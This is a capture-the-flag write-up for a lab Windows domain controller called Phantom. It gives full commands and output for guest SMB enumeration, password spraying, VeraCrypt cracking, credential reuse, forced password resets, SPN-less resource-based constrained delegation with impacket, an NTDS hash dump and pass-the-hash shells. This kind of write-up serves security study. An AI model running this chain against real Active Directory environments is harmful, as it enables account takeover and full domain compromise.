---
name: Phantom
os: Windows (Windows Server 2022)
tags:
summary: PHANTOM is a medium-difficulty Windows Active Directory machine that focuses on insecure credential management and misconfigured delegation permissions. Initial enumeration reveals a guest-accessible SMB share containing exposed onboarding credentials. Further investigation uncovers an encrypted VeraCrypt backup containing plaintext VPN credentials, ultimately leading to authenticated access through WinRM. Privilege escalation involves excessive Active Directory permissions and misconfigured Resource-Based Constrained Delegation (RBCD), resulting in administrative access to the domain controller.
Box Release Date: 2025-08-19
Write Up Publish Date: 2026-12-10
---

### Initial Enumeration
``` bash
ports=$(nmap -Pn -p- --min-rate=1000 -T4 [PHANTOMIP] | grep '^[0-9]' | cut -
d '/' -f 1 |tr '\n' ',' | sed s/,$//)

sudo nmap -sC -sV -p$ports [PHANTOM IP]
```

**Nmap Results:**
``` 
Starting Nmap 7.95 ( https://nmap.org ) at 2026-11-26 06:15 EST
Nmap scan report for phantom.vl (10.129.234.63)
Host is up (0.065s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-11-26 11:15:31Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: phantom.vl0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC.phantom.vl
| Not valid before: 2026-11-25T09:59:04
|_Not valid after:  2027-05-27T09:59:04
| rdp-ntlm-info: 
|   Target_Name: PHANTOM
|   NetBIOS_Domain_Name: PHANTOM
|   NetBIOS_Computer_Name: DC
|   DNS_Domain_Name: phantom.vl
|   DNS_Computer_Name: DC.phantom.vl
|   DNS_Tree_Name: phantom.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-11-26T11:16:20+00:00
|_ssl-date: 2026-11-26T11:17:00+00:00; -5s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49675/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc         Microsoft Windows RPC
49682/tcp open  msrpc         Microsoft Windows RPC
57265/tcp open  msrpc         Microsoft Windows RPC
57290/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-11-26T11:16:22
|_  start_date: N/A
|_clock-skew: mean: -5s, deviation: 0s, median: -6s
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled and required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 97.13 seconds
``` 

Nmap finds multiple findings that point to a Windows Domain Controller.
Hostname: `DC`
Domain: `phantom.vl` 

I mapped those names to the lab address in my local `/etc/hosts` file.
```bash
echo "10.129.234.63 phantom.vl DC.phantom.vl DC" | sudo tee -a /etc/hosts
```

An alternative is using `netexec` to make a host file then put it into  the local `/etc/hosts` file.
``` bash
nxc smb 10.129.234.63 --generate-hosts-file hosts
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:False) (Null Auth:True)

sudo tee -a /etc/hosts < hosts
```

When generating the hosts file, I noticed that it returned `(Null Auth:True)`. Therefore, we can try empty credentials with NetExec.
``` bash
nxc smb phantom.vl -u '' -p '' --shares
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\: 
SMB         10.129.234.63   445    DC               [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

Since we get an “access denied” message, let's try the guest account and see if it's usable.
``` bash
nxc smb phantom.vl -u 'guest' -p '' --shares

SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\guest: 
SMB         10.129.234.63   445    DC               [*] Enumerated shares
SMB         10.129.234.63   445    DC               Share           Permissions     Remark
SMB         10.129.234.63   445    DC               -----           -----------     ------
SMB         10.129.234.63   445    DC               ADMIN$                          Remote Admin
SMB         10.129.234.63   445    DC               C$                              Default share
SMB         10.129.234.63   445    DC               Departments Share                 
SMB         10.129.234.63   445    DC               IPC$            READ            Remote IPC
SMB         10.129.234.63   445    DC               NETLOGON                        Logon server share 
SMB         10.129.234.63   445    DC               Public          READ            
SMB         10.129.234.63   445    DC               SYSVOL                          Logon server share 
```

Looking at the results, we see an interesting share called `Departments Share`. However, we cannot access it since we don't have the right permissions.

Digging into the `public` shares, we see `tech_support_email.eml`. Let's download it and inspect it.
``` bash
smbclient //phantom.vl/Public -U 'guest'
Password for [WORKGROUP\guest]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Thu Jul 11 05:03:14 2024
  ..                                DHS        0  Thu Aug 14 01:55:49 2025
  tech_support_email.eml              A    14565  Sat Jul  6 06:08:43 2024

                6127103 blocks of size 4096. 1736527 blocks available
smb: \> get tech_support_email.eml
getting file \tech_support_email.eml of size 14565 as tech_support_email.eml (12.8 KiloBytes/sec) (average 12.8 KiloBytes/sec)
```

Upon inspecting the contents of the email, we find a Base64 attachment.
```
Content-Type: multipart/mixed; boundary="===============6932979162079994354=="
MIME-Version: 1.0
From: alucas@phantom.vl
To: techsupport@phantom.vl
Date: Sat, 06 Jul 2024 12:02:39 -0000
Subject: New Welcome Email Template for New Employees

--===============6932979162079994354==
Content-Type: text/plain; charset="us-ascii"
MIME-Version: 1.0
Content-Transfer-Encoding: 7bit


Dear Tech Support Team,

I have finished the new welcome email template for onboarding new employees.

Please find attached the example template. Kindly start using this template for all new employees.

Best regards,
Anthony Lucas
    
--===============6932979162079994354==
Content-Type: application/pdf
MIME-Version: 1.0
Content-Transfer-Encoding: base64
Content-Disposition: attachment; filename="welcome_template.pdf"

<snip>
0WFARrGnFuP22/5TtdtXt+/jyipum1inY9weOxAZE6JARCiNeAnb/e8LCFxHCKHmKrNoQHqltPCi
/CjpheeALJ1+lwFBMiICCqIUBN0pSa5xb9YrY6zbE+6yM7mDTK+lLdCqRyZAvYPXb5JANUF0bUNQ
Lqvk12sBapzUQi5oBVnNp6gjJBvx9P/rTFjFDKk9daZHh0wQMiGovIqpzUaVPbFFy8iExIAJCeNl
7HYdO6Qz7dGh0c4z1lFdYIcoUQ2f2+HVCWR4DYXMITBndKXuQMIALqe865OMiByUIaKt83qqNp8M
iOa6VhFQCGZEsT4gkDDZ2w6NrrzMPq6z9/48dYoxx1yDXpYQaMzTm/b3c/DZHXcmy7FvppudJDNr
VcBqRuZoT9PR/lEiJmO4KK9qyhV/0zpDiWe9xR3HN0xeoq18tDJOks03rdi0t7ir2wVcxsLMcvZC
vfegOsRRV6Cxu8nun0eIuWm6RUN+HS7P3CGZhQVzT9sIssTNul1xuVvXAM3pTO/tbI/hGJPq35uB
LqN0aC7jyvrPxMdw1l462BZ7J5DdPD21va/ArP87fMvTmfW1b6DhO/tDRZ33DbYi6Gd1j8f2rfsH
gCembQplbmRzdHJlYW0KZW5kb2JqCgozIDAgb2JqCjYxNwplbmRvYmoKCjE2IDAgb2JqCjw8L0xl
bmd0aCAxNyAwIFIvRmlsdGVyL0ZsYXRlRGVjb2RlL0xlbmd0aDEgODQwOD4+CnN0cmVhbQp4nN1Z
eVwT1/Y/d5ZEXNAIAawsE8JeCEpYCrZYbF1wAQUEtXUJyUCiIZNmBhStYtyq1qWuffiQ1rWWp9Za
<snip>
--===============6932979162079994354==--
```

To decode the base64 attachment we can copy it into a seperate .txt file and then decode it:
``` bash
base64 -d base64.txt > welcome_template.pdf
```

Upon decoding it we get the following attachment.
![[999 - Machines/MEDIUM/Phantom/Images/Pasted image 20261126154049.png|866]]

We have the password, however we don't have the username, since we have access as guest we can use `netexec` with rid to enumerates users.
``` bash
netexec smb phantom.vl -u guest -p '' --rid-brute | grep SidTypeUser | cut -d'\' -f2 | cut -d' ' -f1 > users.txt
```

Then we can try a password spray using Kerbrute.
``` bash
kerbrute passwordspray -d phantom.vl --dc dc.phantom.vl users.txt 'Ph4nt0m@5t4rt!'

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 11/26/26 - Ronnie Flathers @ropnop

2026/11/26 16:05:32 >  Using KDC(s):
2026/11/26 16:05:32 >   dc.phantom.vl:88

2026/11/26 16:05:34 >  [+] VALID LOGIN:  ibryant@phantom.vl:Ph4nt0m@5t4rt!
2026/11/26 16:05:35 >  Done! Tested 30 logins (1 successes) in 2.932 seconds
```

We have a hit for the user ```ibryant```. Let's confirm it just to make sure.
```bash
❯ nxc smb phantom.vl -u 'ibryant' -p 'Ph4nt0m@5t4rt!'
SMB         10.129.110.119  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.110.119  445    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
❯ nxc ldap phantom.vl -u 'ibryant' -p 'Ph4nt0m@5t4rt!'
LDAP        10.129.110.119  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.110.119  389    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
❯ nxc winrm phantom.vl -u 'ibryant' -p 'Ph4nt0m@5t4rt!'
WINRM       10.129.110.119  5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl)
WINRM       10.129.110.119  5985   DC               [-] phantom.vl\ibryant:Ph4nt0m@5t4rt!
```

Unfortunately, since we don't have access to a shell, we have more enumeration to do. Let's check what we have access to.
``` bash
nxc smb phantom.vl -u 'ibryant' -p 'Ph4nt0m@5t4rt!' --shares

SMB         10.129.138.18   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.138.18   445    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
SMB         10.129.138.18   445    DC               [*] Enumerated shares
SMB         10.129.138.18   445    DC               Share           Permissions     Remark
SMB         10.129.138.18   445    DC               -----           -----------     ------
SMB         10.129.138.18   445    DC               ADMIN$                          Remote Admin
SMB         10.129.138.18   445    DC               C$                              Default share
SMB         10.129.138.18   445    DC               Departments Share READ
SMB         10.129.138.18   445    DC               IPC$            READ            Remote IPC
SMB         10.129.138.18   445    DC               NETLOGON        READ            Logon server share
SMB         10.129.138.18   445    DC               Public          READ
SMB         10.129.138.18   445    DC               SYSVOL          READ            Logon server share
```

Let's check the Departments Share.
```
smbclient //phantom.vl/'Departments Share' -U 'ibryant@phantom.vl'
Password for [ibryant@PHANTOM.VL]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sat Jul  6 06:25:31 2024
  ..                                DHS        0  Thu Aug 14 01:55:49 2025
  Finance                             D        0  Sat Jul  6 06:25:11 2024
  HR                                  D        0  Sat Jul  6 06:21:31 2024
  IT                                  D        0  Thu Jul 11 04:59:02 2024

                6127103 blocks of size 4096. 2386974 blocks available
```

Here are the respective files for each of the directories:

Finance
```
smb: \Finance\> ls
  .                                   D        0  Sat Jul  6 06:25:11 2024
  ..                                  D        0  Sat Jul  6 06:25:31 2024
  Expense_Reports.pdf                 A   709718  Sat Jul  6 06:25:11 2024
  Invoice-Template.pdf                A   190135  Sat Jul  6 06:23:54 2024
  TaxForm.pdf                         A   160747  Sat Jul  6 06:22:58 2024
```

HR 
```
smb: \HR\> ls
  .                                   D        0  Sat Jul  6 06:21:31 2024
  ..                                  D        0  Sat Jul  6 06:25:31 2024
  Employee-Emergency-Contact-Form.pdf      A    21861  Sat Jul  6 06:21:31 2024
  EmployeeHandbook.pdf                A   296436  Sat Jul  6 06:16:25 2024
  Health_Safety_Information.pdf       A  3940231  Sat Jul  6 06:20:39 2024
  NDA_Template.pdf                    A    18790  Sat Jul  6 06:17:33 2024
```

IT
```
smb: \IT\> ls
  .                                   D        0  Thu Jul 11 04:59:02 2024
  ..                                  D        0  Sat Jul  6 06:25:31 2024
  Backup                              D        0  Sat Jul  6 08:04:34 2024
  mRemoteNG-Installer-1.76.20.24615.msi      A 43593728  Sat Jul  6 06:14:26 2024
  TeamViewerQS_x64.exe                A 32498992  Sat Jul  6 06:26:59 2024
  TeamViewer_Setup_x64.exe            A 80383920  Sat Jul  6 06:27:15 2024
  veracrypt-1.26.7-Ubuntu-22.04-amd64.deb      A  9201076  Sun Oct  1 10:30:37 2023
  Wireshark-4.2.5-x64.exe             A 86489296  Sat Jul  6 06:14:08 2024
  ---
  smb: \IT\Backup\> ls
  .                                   D        0  Sat Jul  6 08:04:34 2024
  ..                                  D        0  Thu Jul 11 04:59:02 2024
  IT_BACKUP_201123.hc                 A 12582912  Sat Jul  6 08:04:14 2024
```

Looking at ``` IT_BACKUP_201123.hc``` it is an encrypted file that is created by veracrypt which we can find an installer from the `/IT/` directory. VeraCrypt is an open-source disk encryption utility that supports encrypted file containers, partitions, and storage devices. The `.hc` extension, combined with the presence of a VeraCrypt installer in the IT directory, suggests that the backup is a VeraCrypt-encrypted volume.

We first create a list with the help of ChatGPT based on the requirement: *Should you need to crack a hash, use a short custom wordlist based on company name and simple mutation rules commonly seen in real life passwords (e.g. year and a special character).*
``` bash
cat > phantom_wordlist.txt << 'EOF'
phantom
Phantom
PHANTOM
phantom!
Phantom!
PHANTOM!
phantom@
Phantom@
phantom#
Phantom#
phantom$
Phantom$

phantom2022
Phantom2022
phantom2022!
Phantom2022!
phantom2022@
Phantom2022@
phantom2022#
Phantom2022#

phantom2023
Phantom2023
phantom2023!
Phantom2023!
phantom2023@
Phantom2023@
phantom2023#
Phantom2023#

phantom2024
Phantom2024
phantom2024!
Phantom2024!
phantom2024@
Phantom2024@
phantom2024#
Phantom2024#

phantom2025
Phantom2025
phantom2025!
Phantom2025!
phantom2025@
Phantom2025@
phantom2025#
Phantom2025#

phantom2026
Phantom2026
phantom2026!
Phantom2026!
phantom2026@
Phantom2026@
phantom2026#
Phantom2026#

Phantom22!
Phantom23!
Phantom24!
Phantom25!
Phantom26!

Ph4ntom
Ph4ntom!
Ph4ntom2022!
Ph4ntom2023!
Ph4ntom2024!
Ph4ntom2025!
Ph4ntom2026!

2022phantom
2022Phantom
2022Phantom!
2023phantom
2023Phantom
2023Phantom!
2024phantom
2024Phantom
2024Phantom!
2025phantom
2025Phantom
2025Phantom!
2026phantom
2026Phantom
2026Phantom!
EOF
```

Then, with the custom wordlist, we can crack it using Hashcat in mode 13723 for VeraCrypt and get the password.
```bash
hashcat  -m 13723 IT_BACKUP_201123.hc ~/Desktop/PHANTOM/wordlist/phantom_wordlist.txt 
<SNIP>
IT_BACKUP_201123.hc:Phantom2023!

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13723 (VeraCrypt SHA512 + XTS 1536 bit (legacy))
Hash.Target......: IT_BACKUP_201123.hc
Time.Started.....: Sun Nov 29 00:33:26 2026 (6 secs)
Time.Estimated...: Sun Nov 29 00:33:32 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-128 bytes)
Guess.Base.......: Feed (/home/friedyakisoba/Desktop/PHANTOM/wordlist/phantom_wordlist.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:       16 H/s (4.95ms) @ Accel:928 Loops:1000 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 87/87 (100.00%)
Rejected.........: 0/87 (0.00%)
Restore.Point....: 0/87 (0.00%), Iterations:499999
Restore.Sub......: #01:0/499000
Candidate.Engine.: Host Generator + PCIe
Candidates.#01...: phantom -> 2026Phantom!

Started: Sun Nov 29 00:33:21 2026
Stopped: Sun Nov 29 00:33:32 2026
```

We can then mount it with VeraCrypt and see what it contains.
``` bash
sudo veracrypt IT_BACKUP_201123.hc /mnt --password='Phantom2023!'
```

Let's check what's inside.
``` bash
 ls -la /mnt
total 11196
drwx------  4 friedyakisoba friedyakisoba   16384 Dec 31  1969  .
drwxr-xr-x 19 root          root             4096 Nov 25 20:28  ..
drwx------  2 friedyakisoba friedyakisoba    1024 Jul  6  2024 '$RECYCLE.BIN'
-rwx------  1 friedyakisoba friedyakisoba   47391 Jul  6  2024  azure_vms_0805.json
-rwx------  1 friedyakisoba friedyakisoba   47391 Jul  6  2024  azure_vms_1023.json
-rwx------  1 friedyakisoba friedyakisoba   47391 Jul  6  2024  azure_vms_1104.json
-rwx------  1 friedyakisoba friedyakisoba   47391 Jul  6  2024  azure_vms_1123.json
-rwx------  1 friedyakisoba friedyakisoba 1012407 Jul  6  2024  splunk_logs_1003
-rwx------  1 friedyakisoba friedyakisoba 1012407 Jul  6  2024  splunk_logs_1102
-rwx------  1 friedyakisoba friedyakisoba 1012407 Jul  6  2024  splunk_logs1203
drwx------  2 friedyakisoba friedyakisoba    1024 Jul  6  2024 'System Volume Information'
-rwx------  1 friedyakisoba friedyakisoba   19348 Jul  6  2024  ticketing_system_backup.zip
-rwx------  1 friedyakisoba friedyakisoba 8191211 Jul  6  2024  vyos_backup.tar.gz
```

Looking at the mounted file, we see a lot of logs referring to Azure and Splunk that do not reveal anything important. What stands out is the vyos_backup.tar.gz file. Upon unzipping it, we see a Linux file system. Upon further research, we find that VyOS is an open-source, Linux-based OS built on Debian that is used for routing, firewalling, and VPNs. Upon additional research, we find that sensitive files are stored in the `/config/` directory. Upon digging, we see a plaintext password stored in the `/config/config.boot` file.
```
vpn {
    sstp {
        authentication {
            local-users {
                username lstanley {
                    password "gB6XTcqVP5MlP7Rc"
                }
            }
            mode "local"
        }
        client-ip-pool SSTP-POOL {
            range "10.0.0.2-10.0.0.100"
        }
        default-pool "SSTP-POOL"
        gateway-address "10.0.0.1"
        ssl {
            ca-certificate "CA"
            certificate "Server"
        }
    }
}
```

We can try to log in with NetExec to confirm whether the credentials work for lstanley, who showed up during our previous enumeration of users with `--rid-brute`.
``` bash
nxc smb phantom.vl -u 'lstanley' -p 'gB6XTcqVP5MlP7Rc' --shares

SMB         10.129.110.119  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.110.119  445    DC               [-] phantom.vl\lstanley:gB6XTcqVP5MlP7Rc STATUS_LOGON_FAILURE
```

Unfortunately, the credentials didn't work, so we can try password spraying with Kerbrute using this password and the list of users we saved earlier in users.txt.
``` bash
❯ kerbrute passwordspray -d phantom.vl --dc dc.phantom.vl users.txt 'gB6XTcqVP5MlP7Rc'

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 11/29/26 - Ronnie Flathers @ropnop

2026/11/29 01:23:29 >  Using KDC(s):
2026/11/29 01:23:29 >   dc.phantom.vl:88

2026/11/29 01:23:30 >  [+] VALID LOGIN:  svc_sspr@phantom.vl:gB6XTcqVP5MlP7Rc
2026/11/29 01:23:31 >  Done! Tested 30 logins (1 successes) in 2.117 seconds
```

We get a hit for the user `svc_sspr`. Let's confirm whether the credentials work.
``` bash
❯ nxc smb phantom.vl -u 'svc_sspr' -p 'gB6XTcqVP5MlP7Rc'
SMB         10.129.110.119  445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.110.119  445    DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
❯ nxc ldap phantom.vl -u 'svc_sspr' -p 'gB6XTcqVP5MlP7Rc'
LDAP        10.129.110.119  389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.110.119  389    DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
❯ nxc winrm phantom.vl -u 'svc_sspr' -p 'gB6XTcqVP5MlP7Rc'
WINRM       10.129.110.119  5985   DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl)
WINRM       10.129.110.119  5985   DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc (Pwn3d!)
```

We now have access to a shell and the flag.
``` bash
❯ evil-winrm -i phantom.vl -u 'svc_sspr' -p 'gB6XTcqVP5MlP7Rc'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_sspr\Documents>

*Evil-WinRM* PS C:\Users\svc_sspr\Desktop> cat user.txt
[REDACTED]
```

# Privilage Escalation

## Enumeration
After running `netexec` to perform the directory data collection, Bloodhound shows that `ibryant's` had no special permissions over other users, I gained nothing. Therefore, I pivoted to the previous user I had access to, ```svc_sspr```.
``` bash
❯ nxc ldap dc.phantom.vl -u ibryant -p 'Ph4nt0m@5t4rt!' --bloodhound -c All --dns-server 10.129.234.63
LDAP        10.129.234.63   389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.234.63   389    DC               [+] phantom.vl\ibryant:Ph4nt0m@5t4rt!
LDAP        10.129.234.63   389    DC               Resolved collection methods: acl, psremote, rdp, trusts, group, dcom, container, objectprops, session, localadmin
LDAP        10.129.234.63   389    DC               Done in 0M 28S
LDAP        10.129.234.63   389    DC               Compressing output into /home/friedyakisoba/.nxc/logs/DC_10.129.234.63_2026-12-01_005006_bloodhound.zip
```

Looking at ```svc_sspr```, we see that it has the ForceChangePassword permission over 3 accounts.
![[999 - Machines/MEDIUM/Phantom/Images/Pasted image 20261207003631.png]]

Using the "Shortest paths from Owned object to Tier Zero" query, we can see that all three accounts can reach Tier Zero, though I chose ```wsilva```.

Additionally, all 3 accounts are members of `ICT SECURITY@PHANTOM.VL`, which has the ```AddAllowedToAct``` permission, allowing us to perform an RBCD attack.

Resource-Based Constrained Delegation (RBCD) allows a resource to determine which accounts can authenticate on behalf of other users. BloodHound revealed that the `ICT SECURITY` group holds the `AddAllowedToAct` permission over `DC.phantom.vl`, allowing its members to modify the domain controller’s delegation policy. Combined with `svc_sspr`’s `ForceChangePassword` permissions, this misconfiguration presents a potential privilege escalation path to domain administrator access.
![[999 - Machines/MEDIUM/Phantom/Images/Pasted image 20261207003658.png|1239]]

I'll use NetExec to change wsilva's password.
``` bash
nxc smb dc.phantom.vl -u svc_sspr -p 'gB6XTcqVP5MlP7Rc' -M change-password -o USER=wsilva NEWPASS='pass123'
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\svc_sspr:gB6XTcqVP5MlP7Rc
CHANGE-P... 10.129.234.63   445    DC               [+] Successfully changed password for wsilva
```

Let's confirm it:
```bash
nxc smb dc.phantom.vl -u wsilva -p 'pass123'
SMB         10.129.234.63   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.234.63   445    DC               [+] phantom.vl\wsilva:pass123!!
```

Unfortunately, since the machine quota is zero, we cannot add any computers to act on our behalf. What this means is that the users cannot create computer accounts through the default quota. This is significant because traditional RBCD attacks commonly rely on creating a computer account with a Service Principal Name (SPN) under the attacker’s control.
``` bash
nxc ldap dc.phantom.vl -u wsilva -p 'pass123' -M maq
LDAP        10.129.234.63   389    DC               [*] Windows Server 2022 Build 20348 (name:DC) (domain:phantom.vl) (signing:None) (channel binding:No TLS cert)
LDAP        10.129.234.63   389    DC               [+] phantom.vl\wsilva:pass123!!
MAQ         10.129.234.63   389    DC               [*] Getting the MachineAccountQuota
MAQ         10.129.234.63   389    DC               MachineAccountQuota: 0
```

**Fortunately, there is a step-by-step RBCD on SPN-less users for tackling this on [The Hacker Recipes](https://www.thehacker.recipes/ad/movement/kerberos/delegations/rbcd#rbcd-on-spn-less-users).**

We will add ```wsilva``` so that it can act on behalf of ```DC$```.
``` bash
impacket-rbcd -delegate-from wsilva -delegate-to 'DC$' -dc-ip 10.129.234.63 -action write 'phantom.vl/wsilva:pass123'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] wsilva can now impersonate users on DC$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     wsilva       (S-1-5-21-4029599044-1972224926-2225194048-1114)
```

We can then extract the TGT using ```impacket-getTGT```
``` bash
impacket-getTGT -hashes :$(pypykatz crypto nt "pass123") "phantom.vl/wsilva"
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in wsilva.ccache
```

Here we can display the ```Ticket Session Key```: 
``` bash
impacket-describeTicket wsilva.ccache
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Number of credentials in cache: 1
[*] Parsing credential[0]:
[*] Ticket Session Key            : 61b24a784f95f3bb02fccb690994d570
[*] User Name                     : wsilva
[*] User Realm                    : PHANTOM.VL
[*] Service Name                  : krbtgt/PHANTOM.VL
[*] Service Realm                 : PHANTOM.VL
[*] Start Time                    : 07/12/2026 05:49:15 AM
[*] End Time                      : 07/12/2026 15:49:15 PM
[*] RenewTill                     : 08/12/2026 05:49:15 AM
[*] Flags                         : (0x50e10000) forwardable, proxiable, renewable, initial, pre_authent, enc_pa_rep
[*] KeyType                       : rc4_hmac
[*] Base64(key)                   : YbJKeE+V87sC/MtpCZTVcA==
[*] Decoding unencrypted data in credential[0]['ticket']:
[*]   Service Name                : krbtgt/PHANTOM.VL
[*]   Service Realm               : PHANTOM.VL
[*]   Encryption type             : aes256_cts_hmac_sha1_96 (etype 18)
[-] Could not find the correct encryption key! Ticket is encrypted with aes256_cts_hmac_sha1_96 (etype 18), but no keys/creds were supplied
```

Now we take that session key and update the NT hash.
``` bash
impacket-changepasswd -newhashes :61b24a784f95f3bb02fccb690994d570 phantom/wsilva:pass123@dc.phantom.vl
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Changing the password of phantom\wsilva
[*] Connecting to DCE/RPC as phantom\wsilva
[*] Password was changed successfully.
[!] User might need to change their password at next logon because we set hashes (unless password never expires is set).
```

Then we can request a delegated service ticket.
``` bash
  KRB5CCNAME="wsilva.ccache" impacket-getST -u2u -impersonate "Administrator" -spn "cifs/DC.phantom.vl" -k -no-pass "phantom.vl/wsilva"
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Impersonating Administrator
[*] Requesting S4U2self+U2U
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@cifs_DC.phantom.vl@PHANTOM.VL.ccache
```

``` bash
❯ KRB5CCNAME=Administrator@cifs_DC.phantom.vl@PHANTOM.VL.ccache nxc smb dc.phantom.vl --use-kcache
SMB         dc.phantom.vl   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         dc.phantom.vl   445    DC               [+] phantom.vl\Administrator from ccache (Pwn3d!)
```

We can now dump the admin hash and gain access to an admin shell.
``` bash
❯ KRB5CCNAME=Administrator@cifs_DC.phantom.vl@PHANTOM.VL.ccache nxc smb dc.phantom.vl --use-kcache --ntds
SMB         dc.phantom.vl   445    DC               [*] Windows Server 2022 Build 20348 x64 (name:DC) (domain:phantom.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         dc.phantom.vl   445    DC               [+] phantom.vl\Administrator from ccache (Pwn3d!)
SMB         dc.phantom.vl   445    DC               [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         dc.phantom.vl   445    DC               Administrator:500:aad3b435b51404eeaad3b435b51404ee:aa2abd9db4f5984e657f834484512117:::
```

``` bash
evil-winrm -i dc.phantom.vl -u administrator -H aa2abd9db4f5984e657f834484512117

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\Administrator\Desktop>
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
[redacted]
```


